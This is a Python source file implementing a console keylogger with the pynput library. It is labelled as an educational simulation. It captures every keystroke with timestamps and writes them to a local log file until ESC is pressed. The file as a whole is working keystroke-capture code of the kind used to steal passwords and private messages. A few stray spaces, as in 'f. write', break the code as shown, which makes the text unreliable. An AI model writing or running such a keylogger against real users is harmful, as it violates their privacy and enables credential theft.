from pynput import keyboard
from datetime import datetime
import os

class KeyloggerConsole:
    def __init__(self):
        self.log_file = None
        self.keys_pressed = []
        self.setup_log_file()

    def setup_log_file(self):
        """Create log file with timestamp"""
        if not os.path.exists('logs'):
            os.makedirs('logs')

        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        self.log_file = f"logs/keylog_console_{timestamp}. txt"

        with open(self.log_file, 'w') as f:
            f.write(f"Keylogger Started: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("=" * 50 + "\n\n")

        print(f"[+] Logging to: {self.log_file}")
        print("[+] Press ESC to stop logging\n")

    def on_press(self, key):
        """Handle key press events"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S. %f")[:-3]

        try:
            key_str = key.char
            log_entry = f"[{timestamp}] Key: {key_str}"
        except AttributeError:
            key_str = str(key).replace("Key.", "")
            log_entry = f"[{timestamp}] Special: {key_str}"

        print(log_entry)

        with open(self.log_file, 'a') as f:
            f. write(log_entry + "\n")

        if key == keyboard.Key.esc:
            print("\n[!] ESC pressed.  Stopping keylogger...")
            return False

    def start(self):
        """Start the keylogger"""
        print("=" * 50)
        print("  KEYLOGGER SIMULATION - CONSOLE VERSION")
        print("  Educational Purpose Only")
        print("=" * 50)
        print()

        with keyboard.Listener(on_press=self.on_press) as listener:
            listener.join()

        print(f"\n[+] Log saved to: {self.log_file}")
        print("[+] Keylogger stopped.")

def main():
    """Main function"""
    keylogger = KeyloggerConsole()
    keylogger.start()

if __name__ == "__main__":
    main()
